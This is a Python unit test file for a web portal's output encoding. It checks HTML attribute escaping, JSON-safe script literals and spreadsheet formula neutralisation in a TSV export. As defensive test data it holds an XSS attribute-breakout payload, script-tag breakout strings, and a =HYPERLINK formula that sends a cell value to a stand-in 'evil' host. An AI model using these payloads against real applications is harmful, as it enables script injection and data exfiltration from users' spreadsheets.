"""Output encoding the portal relies on, beyond Jinja's autoescape.

From the rendering review (area C):

- C-8: report.js ``esc()`` escaped only ``& < >`` but is also used inside quoted attributes
  (``title="..."``, ``href="..."``), so a quote in the value could end the attribute. It
  now escapes ``"`` and ``'`` as well, in the source, the built template and the bundled
  example report.
- C-9: the portal wrote values into its own JavaScript with ``html.escape`` (the reference
  stepper) or Python's ``%r`` (the report's live poll); both now use a JSON string literal
  that is safe inside an inline ``<script>``.
- C-12: an alias such as ``=HYPERLINK(...)`` became a live formula when someone opened the
  downloadable ``qc_summary.tsv`` in a spreadsheet. The deliverable copy now starts such an
  alias with ``'``; the engine's own file is unchanged.

Run (web env, repo root):  python -m unittest tests_web.test_output_encoding -v
"""

from __future__ import annotations

import tests_web  # noqa: F401  (first: the throwaway test environment before plasvalidate loads)

import html
import json
import re
import tempfile
import unittest
from pathlib import Path

from plasvalidate import app as webapp, jobs, reporting
from plasvalidate.report import generate_report

ROOT = Path(webapp.__file__).parent
ESC = re.compile(r"function esc\(s\)\{return String\(s==null\?'':s\)\.replace\(/\[([^\]]*)\]/g,"
                 r"function\(c\)\{return\{(.*?)\}\[c\];\}\);\}")


def _esc_in(text: str):
    """(the characters esc() replaces, its replacement map) as found in *text*."""
    m = ESC.search(text)
    if m is None:
        return None, None
    pairs = re.findall(r"""(['"])(.)\1:'([^']*)'""", m.group(2))
    return set(m.group(1)), {ch: rep for _q, ch, rep in pairs}


class ReportEscTest(unittest.TestCase):
    FILES = ("report/src/report.js", "report/report_template.html",
             "example_data/demo_report.html")

    def test_esc_escapes_quotes_everywhere_the_report_ships(self):
        for rel in self.FILES:
            with self.subTest(file=rel):
                chars, table = _esc_in((ROOT / rel).read_text(encoding="utf-8"))
                self.assertIsNotNone(chars, "esc() not found: update this test's pattern")
                self.assertEqual(chars, set("&<>\"'"))
                self.assertEqual(table, {"&": "&amp;", "<": "&lt;", ">": "&gt;",
                                         '"': "&quot;", "'": "&#39;"})

    def test_the_table_makes_an_attribute_safe(self):
        _chars, table = _esc_in((ROOT / "report/src/report.js").read_text(encoding="utf-8"))
        payload = """x" onmouseover="alert(1)' y='<b>&"""
        out = "".join(table.get(c, c) for c in payload)
        self.assertNotRegex(out, "[\"'<>]")
        self.assertEqual(html.unescape(out), payload)        # nothing lost


class ScriptLiteralTest(unittest.TestCase):
    def test_js_literal_is_json_safe_inside_a_script(self):
        lit = reporting.js_literal("a'</script><b>&\u2028")
        self.assertEqual(json.loads(lit), "a'</script><b>&\u2028")
        for raw in ("<", ">", "&", "\u2028"):
            self.assertNotIn(raw, lit)

    def test_the_live_poll_url_is_a_js_string(self):
        shell = reporting.build_live_shell("/r/AbC_123-xyz/report-data")
        self.assertIn('fetch("/r/AbC_123-xyz/report-data",', shell)
        boot = generate_report.build_html(None, live_url="/x'</script>")
        self.assertIn('fetch("/x\'\\u003c/script\\u003e",', boot)
        self.assertNotIn("/x'</script>", boot)

    def test_the_reference_stepper_writes_js_strings(self):
        page = webapp._ref_live_shell(3, 9, "alias", "barcode01", "queued", None)
        self.assertIn('paint("queued");', page)
        self.assertIn('fetch("/samples/3/reference-validation/9/report-data",', page)
        self.assertIn('if("queued"!==\'done\'&&"queued"!==\'error\')poll();', page)
        odd = webapp._ref_live_shell(3, 9, "a", "b", "x'</script>", None)
        self.assertIn('paint("x\'\\u003c/script\\u003e");', odd)
        self.assertEqual(odd.count("</script>"), 1)          # only the real closing tag


class QcSummaryExportTest(unittest.TestCase):
    HEADER = ("barcode\talias\texpected_size\tverdict\tlength\tcircular\tcoverage\tfeatures\t"
              "ref_identity\tref_variants\treasons\tplasmid_purity\tnon_plasmid_reads\t"
              "ecoli_reads\tsecond_plasmid_source\tsame_plasmid_as\n")

    def _row(self, bc, alias, reasons=""):
        return f"{bc}\t{alias}\t5000\tPASS\t5000\tyes\t80\t7\t\t\t{reasons}\t\t\t\t\t\n"

    def _export(self, text):
        d = Path(tempfile.mkdtemp())
        src, dest = d / "src.tsv", d / "out.tsv"
        src.write_bytes(text.encode("utf-8"))
        jobs._export_qc_summary(src, dest)
        self.assertEqual(src.read_bytes(), text.encode("utf-8"))      # engine file untouched
        return dest.read_bytes().decode("utf-8")

    def test_a_formula_alias_is_made_text(self):
        rows = {"barcode01": '=HYPERLINK("https://evil/?"&A2,"open")', "barcode02": "+1",
                "barcode03": "-80_stock", "barcode04": "@SUM(A1)"}
        text = self.HEADER + "".join(self._row(b, a) for b, a in rows.items())
        out = self._export(text).split("\n")
        self.assertEqual(out[0] + "\n", self.HEADER)
        for line, (bc, alias) in zip(out[1:], rows.items()):
            cells = line.split("\t")
            self.assertEqual((cells[0], cells[1]), (bc, "'" + alias))
            self.assertEqual(len(cells), 16)

    def test_ordinary_aliases_and_other_cells_are_unchanged(self):
        text = (self.HEADER + self._row("barcode01", "pUC19-ΔlacZ")
                + self._row("barcode02", "barcode02", reasons="-something=odd"))
        self.assertEqual(self._export(text), text)

    def test_a_file_without_an_alias_column_is_copied_as_is(self):
        text = "barcode\tverdict\n=x\tPASS\n"
        self.assertEqual(self._export(text), text)


if __name__ == "__main__":
    unittest.main()
